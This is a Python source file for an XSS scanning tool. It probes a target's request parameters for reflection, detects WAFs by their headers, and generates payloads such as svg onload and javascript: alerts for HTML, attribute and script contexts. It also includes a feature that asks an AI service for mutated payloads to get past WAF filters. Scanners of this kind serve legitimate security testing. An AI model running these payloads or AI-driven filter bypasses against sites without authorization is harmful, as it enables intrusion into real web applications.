from __future__ import annotations

from copy import deepcopy
import json
import re
import socket
from dataclasses import dataclass, field
from difflib import SequenceMatcher
from threading import Event
from typing import TYPE_CHECKING, Any, Callable
from urllib.error import HTTPError, URLError
from urllib.parse import ParseResult, parse_qs, quote, urlencode, urlsplit, urlunsplit
from urllib.request import HTTPRedirectHandler, Request, build_opener

from .data_models import EvidenceOffset, ParamValue, ScanFinding, ScanTargetConfig

if TYPE_CHECKING:
    from src.ai.engines.dual_engine import AIService

EmitLog = Callable[[str], None]
StopRequested = Callable[[], bool]

XSS_CHECKER = "v3dm0s"
CHECK_PREFIX = "st4r7s"
CHECK_SUFFIX = "3nd"
MIN_EFFICIENCY = 90
DEFAULT_USER_AGENT = "SentinelXSS Pro/1.0"
DELAY_WAITER = Event()

DOM_SOURCES = (
    "location",
    "location.hash",
    "location.search",
    "document.cookie",
    "document.url",
    "document.referrer",
    "window.name",
)
DOM_SINKS = (
    "innerhtml",
    "outerhtml",
    "document.write",
    "insertadjacenthtml",
    "settimeout",
    "setinterval",
    "eval(",
    "function(",
)
WAF_HEADER_MAP = {
    "cf-ray": "Cloudflare",
    "x-sucuri-id": "Sucuri",
    "x-sucuri-block": "Sucuri",
    "x-akamai-transformed": "Akamai",
    "x-cdn": "Generic CDN/WAF",
    "x-firewall": "Generic Firewall",
    "server": "Server Header Hint",
}
FILTER_PROBES = {
    "html": ["<", ">", '"', "'"],
    "comment": ["<", ">", "-->"],
    "attribute": ["<", ">", '"', "'", "`", " "],
    "script": ["<", ">", '"', "'", "`", "/", ";"],
}


class ScanCancelled(RuntimeError):
    pass


class NoRedirectHandler(HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):  # noqa: D401
        return None


@dataclass(slots=True)
class HTTPResponseData:
    final_url: str
    status_code: int | None
    headers: dict[str, str]
    text: str


@dataclass(slots=True)
class ReflectionOccurrence:
    position: int
    context: str
    details: dict[str, str] = field(default_factory=dict)
    filter_scores: dict[str, int] = field(default_factory=dict)


@dataclass(slots=True)
class PayloadCheckResult:
    response_status: int | None
    best_efficiency: int
    vulnerable_context_snippet: str
    evidence_offsets: list[EvidenceOffset] = field(default_factory=list)


class XSStrikeAdapter:
    """Lightweight XSStrike-style scanner adapted for in-process GUI usage."""

    def __init__(
        self,
        on_finding: Callable[[ScanFinding], None] | None = None,
        ai_service: AIService | None = None,
    ):
        self.on_finding = on_finding
        self.ai_service = ai_service

    def scan(
        self,
        config: ScanTargetConfig,
        emit_log: EmitLog,
        stop_requested: StopRequested,
    ) -> list[ScanFinding]:
        normalized = self._normalize_config(config)
        findings: list[ScanFinding] = []
        waf_name = "Unknown"

        emit_log(
            f"[*] XSStrike adapter started for {normalized.method} {normalized.url}"
        )

        base_response = self._send_request(normalized, normalized.params, stop_requested)
        waf_name = self._detect_waf(base_response.headers, base_response.status_code)
        emit_log(f"[+] Base request completed with status {base_response.status_code}")
        if waf_name != "Unknown":
            emit_log(f"[+] WAF fingerprint hint: {waf_name}")

        if not normalized.skip_dom:
            for finding in self._analyze_dom(normalized, base_response, waf_name):
                findings.append(finding)
                self._emit_finding(finding)

        if not normalized.params and normalized.method != "JSON":
            emit_log("[!] No injectable parameters discovered in the request.")
            return findings

        candidate_params = list(normalized.params.keys())
        if normalized.method == "JSON" and normalized.json_body:
            candidate_params = self._get_json_paths(normalized.json_body)
        if not candidate_params:
            emit_log("[!] No injectable parameters discovered in the request.")
            return findings

        for param_name in candidate_params:
            ai_bypass_attempted = False
            self._ensure_running(stop_requested)
            emit_log(f"[*] Testing parameter: {param_name}")

            probe_response = self._send_request_with_param(
                normalized,
                param_name,
                XSS_CHECKER,
                stop_requested,
            )
            occurrences = self._find_reflections(probe_response.text, XSS_CHECKER)
            if not occurrences:
                emit_log(f"[-] No reflection found for parameter {param_name}")
                continue

            emit_log(
                f"[+] Reflection discovered for {param_name} in {len(occurrences)} context(s)"
            )
            for occurrence in occurrences:
                self._ensure_running(stop_requested)
                best_standard_efficiency = 0
                standard_payload_confirmed = False
                emit_log(
                    f"[+] Context={occurrence.context} at offset {occurrence.position}"
                )
                self._score_filters(
                    normalized,
                    param_name,
                    occurrence,
                    emit_log,
                    stop_requested,
                )

                for confidence, payload in self._generate_payloads(occurrence):
                    self._ensure_running(stop_requested)
                    emit_log(
                        f"[>] Payload candidate ({confidence}% confidence): {payload}"
                    )
                    check_result = self._check_payload(
                        normalized,
                        param_name,
                        payload,
                        stop_requested,
                    )
                    if check_result.best_efficiency < MIN_EFFICIENCY:
                        best_standard_efficiency = max(
                            best_standard_efficiency,
                            check_result.best_efficiency,
                        )
                        continue

                    finding = ScanFinding(
                        url=normalized.url,
                        method=normalized.method,
                        param=param_name,
                        payload=payload,
                        confidence=confidence,
                        efficiency=check_result.best_efficiency,
                        reflection_type=occurrence.context.upper(),
                        waf_name=waf_name,
                        response_status=check_result.response_status,
                        vulnerable_context_snippet=check_result.vulnerable_context_snippet,
                        evidence_offsets=check_result.evidence_offsets,
                    )
                    findings.append(finding)
                    self._emit_finding(finding)
                    standard_payload_confirmed = True
                    emit_log(
                        f"[!] Confirmed reflected payload for {param_name} "
                        f"(efficiency={check_result.best_efficiency})"
                    )
                    break

                if (
                    not standard_payload_confirmed
                    and normalized.enable_ai_bypass
                    and not ai_bypass_attempted
                    and best_standard_efficiency < MIN_EFFICIENCY
                ):
                    ai_bypass_attempted = True
                    finding = self._attempt_ai_bypass(
                        config=normalized,
                        param_name=param_name,
                        occurrence=occurrence,
                        probe_response=probe_response,
                        waf_name=waf_name,
                        emit_log=emit_log,
                        stop_requested=stop_requested,
                    )
                    if finding is not None:
                        findings.append(finding)
                        self._emit_finding(finding)
                        emit_log(
                            f"[!] Confirmed AI-mutated payload for {param_name} "
                            f"(efficiency={finding.efficiency})"
                        )

        return findings

    def _emit_finding(self, finding: ScanFinding) -> None:
        if self.on_finding is not None:
            self.on_finding(finding)

    def _normalize_config(self, config: ScanTargetConfig) -> ScanTargetConfig:
        method = config.method.upper().strip() or "GET"
        headers = {
            "Accept": "*/*",
            "Accept-Encoding": "identity",
            "User-Agent": DEFAULT_USER_AGENT,
        }
        headers.update(config.headers)

        params = self._clone_params(config.params)
        json_body = deepcopy(config.json_body) if config.json_body is not None else None
        body = config.body or ""
        if method == "GET" and not params:
            params = self._parse_query_string(config.url)
        if method == "POST" and not params and body.strip():
            params = self._parse_form_body(body)
        if method == "JSON" and json_body is None:
            json_body = {}

        timeout_s = max(1.0, float(config.timeout_s or 10.0))
        delay_s = max(0.0, float(config.delay_s or 0.0))
        return ScanTargetConfig(
            url=config.url.strip(),
            method=method,
            params=params,
            body=body,
            json_body=json_body,
            headers=headers,
            cookies=dict(config.cookies),
            timeout_s=timeout_s,
            delay_s=delay_s,
            skip_dom=bool(config.skip_dom),
            follow_redirects=bool(config.follow_redirects),
            encoding=config.encoding,
            enable_ai_bypass=bool(config.enable_ai_bypass),
        )

    def _send_request(
        self,
        config: ScanTargetConfig,
        params_override: dict[str, ParamValue],
        stop_requested: StopRequested,
    ) -> HTTPResponseData:
        self._ensure_running(stop_requested)
        self._wait_delay(config.delay_s, stop_requested)

        target_url = config.url
        headers = dict(config.headers)
        if config.cookies:
            headers["Cookie"] = self._format_cookie_header(config.cookies)

        body_bytes: bytes | None = None
        method = config.method
        if method == "GET":
            target_url = self._replace_query(config.url, params_override)
        elif method == "POST":
            body_bytes = urlencode(params_override, doseq=True).encode("utf-8")
            headers.setdefault("Content-Type", "application/x-www-form-urlencoded")
        elif method == "JSON":
            body_bytes = json.dumps(config.json_body or {}).encode("utf-8")
            headers.setdefault("Content-Type", "application/json")
        else:
            raise ValueError(f"Unsupported HTTP method: {method}")

        request_method = "POST" if method in {"POST", "JSON"} else "GET"
        request = Request(
            target_url,
            data=body_bytes,
            headers=headers,
            method=request_method,
        )
        opener = build_opener(
            NoRedirectHandler() if not config.follow_redirects else HTTPRedirectHandler()
        )

        attempts = 2 if method == "GET" else 1
        last_error: Exception | None = None
        for _ in range(attempts):
            self._ensure_running(stop_requested)
            try:
                with opener.open(request, timeout=config.timeout_s) as response:
                    raw = response.read()
                    return HTTPResponseData(
                        final_url=response.geturl(),
                        status_code=getattr(response, "status", response.getcode()),
                        headers=dict(response.headers.items()),
                        text=self._decode_response(raw, dict(response.headers.items()), config),
                    )
            except HTTPError as exc:
                raw = exc.read() if hasattr(exc, "read") else b""
                headers = dict(exc.headers.items()) if exc.headers else {}
                return HTTPResponseData(
                    final_url=exc.geturl() if hasattr(exc, "geturl") else target_url,
                    status_code=exc.code,
                    headers=headers,
                    text=self._decode_response(raw, headers, config),
                )
            except (socket.timeout, TimeoutError, URLError) as exc:
                last_error = exc
        raise RuntimeError(f"Request failed for {target_url}: {last_error}")

    def _send_request_with_param(
        self,
        config: ScanTargetConfig,
        param_name: str,
        value: str,
        stop_requested: StopRequested,
    ) -> HTTPResponseData:
        if config.method == "JSON":
            updated_json = deepcopy(config.json_body or {})
            self._set_json_value(updated_json, param_name, value)
            request_config = ScanTargetConfig(
                url=config.url,
                method="JSON",
                params=self._clone_params(config.params),
                body=config.body,
                json_body=updated_json,
                headers=dict(config.headers),
                cookies=dict(config.cookies),
                timeout_s=config.timeout_s,
                delay_s=config.delay_s,
                skip_dom=config.skip_dom,
                follow_redirects=config.follow_redirects,
                encoding=config.encoding,
                enable_ai_bypass=config.enable_ai_bypass,
            )
            return self._send_request(
                request_config,
                self._clone_params(config.params),
                stop_requested,
            )

        updated_params = self._clone_params(config.params)
        updated_params[param_name] = self._replace_param_value(
            updated_params.get(param_name),
            value,
        )
        return self._send_request(config, updated_params, stop_requested)

    def _clone_params(self, params: dict[str, ParamValue]) -> dict[str, ParamValue]:
        return {
            key: list(value) if isinstance(value, list) else value
            for key, value in params.items()
        }

    def _replace_param_value(self, existing: ParamValue | None, value: str) -> ParamValue:
        if isinstance(existing, list):
            return [value] * max(1, len(existing))
        return value

    def _get_json_paths(self, data: dict, prefix: str = "") -> list[str]:
        paths: list[str] = []

        def walk(node: Any, current_prefix: str) -> None:
            if isinstance(node, dict):
                for key, value in node.items():
                    child_prefix = f"{current_prefix}.{key}" if current_prefix else key
                    walk(value, child_prefix)
                return

            if isinstance(node, list):
                for index, value in enumerate(node):
                    child_prefix = f"{current_prefix}[{index}]"
                    walk(value, child_prefix)
                return

            if current_prefix:
                paths.append(current_prefix)

        walk(data, prefix)
        return paths

    def _set_json_value(self, data: dict, path: str, value: str) -> None:
        tokens = self._parse_json_path(path)
        if not tokens:
            raise ValueError("JSON path cannot be empty.")

        current: Any = data
        for token in tokens[:-1]:
            current = current[token]

        current[tokens[-1]] = value

    def _parse_json_path(self, path: str) -> list[str | int]:
        tokens: list[str | int] = []
        for match in re.finditer(r"([^\.\[\]]+)|\[(\d+)\]", path):
            key = match.group(1)
            index = match.group(2)
            tokens.append(key if key is not None else int(index))
        return tokens

    def _attempt_ai_bypass(
        self,
        config: ScanTargetConfig,
        param_name: str,
        occurrence: ReflectionOccurrence,
        probe_response: HTTPResponseData,
        waf_name: str,
        emit_log: EmitLog,
        stop_requested: StopRequested,
    ) -> ScanFinding | None:
        if self.ai_service is None:
            emit_log("[AI Bypass] AI service is unavailable; skipping mutated PoC generation.")
            return None

        blocked_tokens = [
            probe
            for probe, score in occurrence.filter_scores.items()
            if score < MIN_EFFICIENCY
        ]
        allowed_tokens = [
            probe
            for probe, score in occurrence.filter_scores.items()
            if score >= MIN_EFFICIENCY
        ]
        snippet = self._extract_context_snippet(
            probe_response.text,
            occurrence.position,
            occurrence.position + len(XSS_CHECKER),
        )
        context_data = {
            "url": config.url,
            "method": config.method,
            "parameter": param_name,
            "reflection_context": occurrence.context,
            "reflection_details": occurrence.details,
            "waf_name": waf_name,
            "blocked_tokens": blocked_tokens,
            "allowed_tokens": allowed_tokens,
            "filter_scores": occurrence.filter_scores,
            "reflection_snippet": snippet,
        }

        emit_log("[AI Bypass] Analyzing WAF rules and generating mutated PoCs...")
        try:
            mutated_payloads = self.ai_service.generate_mutated_pocs(context_data)
        except Exception as exc:
            emit_log(f"[AI Bypass] {self.ai_service.humanize_error(exc)}")
            return None

        if not mutated_payloads:
            emit_log("[AI Bypass] The AI engine did not return usable PoCs.")
            return None

        for payload in mutated_payloads[:5]:
            self._ensure_running(stop_requested)
            emit_log(f"[AI Bypass] Testing mutated PoC: {payload}")
            check_result = self._check_payload(
                config,
                param_name,
                payload,
                stop_requested,
            )
            if check_result.best_efficiency < MIN_EFFICIENCY:
                continue

            return ScanFinding(
                url=config.url,
                method=config.method,
                param=param_name,
                payload=payload,
                confidence=96,
                efficiency=check_result.best_efficiency,
                reflection_type=occurrence.context.upper(),
                waf_name=waf_name,
                response_status=check_result.response_status,
                vulnerable_context_snippet=check_result.vulnerable_context_snippet,
                evidence_offsets=check_result.evidence_offsets,
                is_ai_bypassed=True,
            )

        emit_log("[AI Bypass] No AI-generated payload bypassed the observed filters.")
        return None

    def _find_reflections(self, text: str, probe: str) -> list[ReflectionOccurrence]:
        lower = text.lower()
        probe_lower = probe.lower()
        occurrences: list[ReflectionOccurrence] = []
        start = 0
        while True:
            position = lower.find(probe_lower, start)
            if position == -1:
                break
            context, details = self._detect_context(text, position)
            occurrences.append(
                ReflectionOccurrence(
                    position=position,
                    context=context,
                    details=details,
                )
            )
            start = position + len(probe)
        return occurrences

    def _detect_context(
        self,
        text: str,
        position: int,
    ) -> tuple[str, dict[str, str]]:
        lower = text.lower()
        comment_start = lower.rfind("<!--", 0, position)
        comment_end = lower.find("-->", comment_start if comment_start != -1 else position)
        if comment_start != -1 and (comment_end == -1 or comment_end > position):
            return "comment", {}

        script_open = lower.rfind("<script", 0, position)
        script_close = lower.rfind("</script", 0, position)
        script_end = lower.find("</script", position)
        if script_open > script_close and (script_end == -1 or script_end > position):
            details = {"quote": self._infer_script_quote(text, script_open, position)}
            return "script", details

        tag_start = text.rfind("<", 0, position)
        tag_end = text.find(">", position)
        if tag_start != -1 and tag_end != -1 and tag_start > text.rfind(">", 0, position):
            tag_text = text[tag_start : tag_end + 1]
            details = self._parse_attribute_details(tag_text)
            return "attribute", details

        return "html", {}

    def _infer_script_quote(self, text: str, script_start: int, position: int) -> str:
        segment = text[script_start:position]
        quote = ""
        escaped = False
        for char in segment:
            if escaped:
                escaped = False
                continue
            if char == "\\":
                escaped = True
                continue
            if char in {'"', "'", "`"}:
                quote = "" if quote == char else char
        return quote

    def _parse_attribute_details(self, tag_text: str) -> dict[str, str]:
        details: dict[str, str] = {}
        tag_match = re.match(r"<\s*([^\s>/]+)", tag_text)
        if tag_match:
            details["tag"] = tag_match.group(1).lower()

        attribute_pattern = re.compile(
            r'([^\s=<>\'"/]+)'
            r'(?:\s*=\s*(?:'
            r'"([^"]*)"'
            r"|'([^']*)'"
            r'|`([^`]*)`'
            r'|([^\s>]+)'
            r'))?'
        )
        for match in attribute_pattern.finditer(tag_text):
            name = match.group(1)
            for index, value in enumerate(match.groups()[1:], start=2):
                if value is None:
                    continue
                if XSS_CHECKER in value.lower():
                    details["name"] = name.lower()
                    details["value"] = value
                    details["type"] = "value"
                    details["quote"] = ['"', "'", "`", ""][index - 2]
                    return details
        return details

    def _score_filters(
        self,
        config: ScanTargetConfig,
        param_name: str,
        occurrence: ReflectionOccurrence,
        emit_log: EmitLog,
        stop_requested: StopRequested,
    ) -> None:
        probes = FILTER_PROBES.get(occurrence.context, [])
        for probe in probes:
            self._ensure_running(stop_requested)
            result = self._check_payload(config, param_name, probe, stop_requested)
            occurrence.filter_scores[probe] = result.best_efficiency
            emit_log(
                f"[+] Filter probe for {param_name!r} using {probe!r}: {result.best_efficiency}"
            )

    def _generate_payloads(
        self,
        occurrence: ReflectionOccurrence,
    ) -> list[tuple[int, str]]:
        generated: list[tuple[int, str]] = []

        def add(confidence: int, payload: str) -> None:
            if payload and payload not in {item[1] for item in generated}:
                generated.append((confidence, payload))

        less_than_ok = occurrence.filter_scores.get("<", 100) >= MIN_EFFICIENCY
        quote_ok = (
            occurrence.filter_scores.get('"', 0) >= MIN_EFFICIENCY
            or occurrence.filter_scores.get("'", 0) >= MIN_EFFICIENCY
            or occurrence.filter_scores.get("`", 0) >= MIN_EFFICIENCY
        )

        if occurrence.context in {"html", "comment"} and less_than_ok:
            add(95, "<svg/onload=alert(1)>")
            add(92, "<img src=x onerror=alert(1)>")
            add(88, "<details open ontoggle=alert(1)>")

        if occurrence.context == "attribute":
            attribute_name = occurrence.details.get("name", "")
            quote = occurrence.details.get("quote", '"')
            if attribute_name == "href":
                add(90, "javascript:alert(1)")
            if attribute_name == "srcdoc" and less_than_ok:
                add(94, "<svg/onload=alert(1)>")
            if quote_ok:
                add(93, f"{quote} autofocus onfocus=alert(1) x={quote}")
                add(91, f"{quote}><svg/onload=alert(1)>")

        if occurrence.context == "script":
            quote = occurrence.details.get("quote") or "'"
            add(94, f"{quote};alert(1);//")
            if less_than_ok:
                add(90, "</script><svg/onload=alert(1)>")
            add(86, f"{quote};confirm(1);//")

        if not generated:
            add(80, "<svg/onload=alert(1)>")
            add(75, '" autofocus onfocus=alert(1) x="')

        return generated

    def _check_payload(
        self,
        config: ScanTargetConfig,
        param_name: str,
        payload: str,
        stop_requested: StopRequested,
    ) -> PayloadCheckResult:
        injected = self._apply_encoding(
            f"{CHECK_PREFIX}{payload}{CHECK_SUFFIX}",
            config.encoding,
        )
        response = self._send_request_with_param(config, param_name, injected, stop_requested)
        original_text = response.text
        lower_text = original_text.lower()
        expected = injected.lower()

        evidence_offsets: list[EvidenceOffset] = []
        exact_matches = list(re.finditer(re.escape(expected), lower_text))
        best_efficiency = 0
        best_span = (0, 0)

        if exact_matches:
            for match in exact_matches:
                evidence_offsets.append(EvidenceOffset(match.start(), match.end()))
            best_efficiency = 100
            best_span = (exact_matches[0].start(), exact_matches[0].end())
        else:
            marker_matches = list(re.finditer(re.escape(CHECK_PREFIX), lower_text))
            for marker_match in marker_matches:
                suffix_start = lower_text.find(CHECK_SUFFIX, marker_match.end())
                if suffix_start == -1:
                    continue
                end = suffix_start + len(CHECK_SUFFIX)
                window = lower_text[marker_match.start() : end]
                efficiency = int(SequenceMatcher(None, window, expected).ratio() * 100)
                if efficiency > best_efficiency:
                    best_efficiency = efficiency
                    best_span = (marker_match.start(), end)
                    evidence_offsets = [EvidenceOffset(marker_match.start(), end)]

        snippet = ""
        if best_efficiency:
            snippet = self._extract_context_snippet(original_text, *best_span)

        return PayloadCheckResult(
            response_status=response.status_code,
            best_efficiency=best_efficiency,
            vulnerable_context_snippet=snippet,
            evidence_offsets=evidence_offsets,
        )

    def _extract_context_snippet(self, text: str, start: int, end: int) -> str:
        snippet_start = max(0, start - 200)
        snippet_end = min(len(text), end + 200)
        return text[snippet_start:snippet_end]

    def _analyze_dom(
        self,
        config: ScanTargetConfig,
        response: HTTPResponseData,
        waf_name: str,
    ) -> list[ScanFinding]:
        findings: list[ScanFinding] = []
        script_pattern = re.compile(r"<script\b[^>]*>(.*?)</script>", re.IGNORECASE | re.DOTALL)
        for match in script_pattern.finditer(response.text):
            script_body = match.group(1)
            lowered = script_body.lower()
            sources = [source for source in DOM_SOURCES if source in lowered]
            sinks = [sink for sink in DOM_SINKS if sink in lowered]
            if not sources or not sinks:
                continue

            snippet = self._extract_context_snippet(
                response.text,
                match.start(),
                match.end(),
            )
            findings.append(
                ScanFinding(
                    url=config.url,
                    method=config.method,
                    param="DOM",
                    payload="DOM source/sink analysis",
                    confidence=70,
                    efficiency=100,
                    reflection_type="DOM",
                    waf_name=waf_name,
                    response_status=response.status_code,
                    vulnerable_context_snippet=snippet,
                    evidence_offsets=[EvidenceOffset(match.start(), match.end())],
                )
            )
        return findings

    def _detect_waf(self, headers: dict[str, str], status_code: int | None) -> str:
        lowered = {key.lower(): value for key, value in headers.items()}
        for header_name, label in WAF_HEADER_MAP.items():
            value = lowered.get(header_name)
            if not value:
                continue
            if header_name == "server":
                server_value = value.lower()
                if "cloudflare" in server_value:
                    return "Cloudflare"
                if "sucuri" in server_value:
                    return "Sucuri"
                continue
            return label
        if status_code in {403, 406, 429}:
            return "Possible WAF/Filtering"
        return "Unknown"

    def _decode_response(
        self,
        raw: bytes,
        headers: dict[str, str],
        config: ScanTargetConfig,
    ) -> str:
        content_type = headers.get("Content-Type", "")
        charset_match = re.search(r"charset=([^\s;]+)", content_type, re.IGNORECASE)
        encodings = [
            config.encoding,
            charset_match.group(1) if charset_match else None,
            "utf-8",
            "latin-1",
        ]
        for encoding in encodings:
            if not encoding:
                continue
            try:
                return raw.decode(encoding)
            except (LookupError, UnicodeDecodeError):
                continue
        return raw.decode("utf-8", errors="replace")

    def _replace_query(self, url: str, params: dict[str, ParamValue]) -> str:
        split: ParseResult = urlsplit(url)
        query = urlencode(params, doseq=True)
        return urlunsplit((split.scheme, split.netloc, split.path, query, split.fragment))

    def _format_cookie_header(self, cookies: dict[str, str]) -> str:
        return "; ".join(f"{name}={value}" for name, value in cookies.items())

    def _apply_encoding(self, payload: str, encoding: str | None) -> str:
        if not encoding or encoding == "none":
            return payload
        if encoding == "url":
            return quote(payload)
        return payload

    def _parse_query_string(self, url: str) -> dict[str, list[str]]:
        query = urlsplit(url).query
        return parse_qs(query, keep_blank_values=True)

    def _parse_form_body(self, body: str) -> dict[str, list[str]]:
        return parse_qs(body, keep_blank_values=True)

    def _wait_delay(self, delay_s: float, stop_requested: StopRequested) -> None:
        if delay_s <= 0:
            return
        remaining = delay_s
        while remaining > 0:
            self._ensure_running(stop_requested)
            step = min(0.1, remaining)
            DELAY_WAITER.wait(step)
            remaining -= step

    def _ensure_running(self, stop_requested: StopRequested) -> None:
        if stop_requested():
            raise ScanCancelled("Scan cancelled by user.")
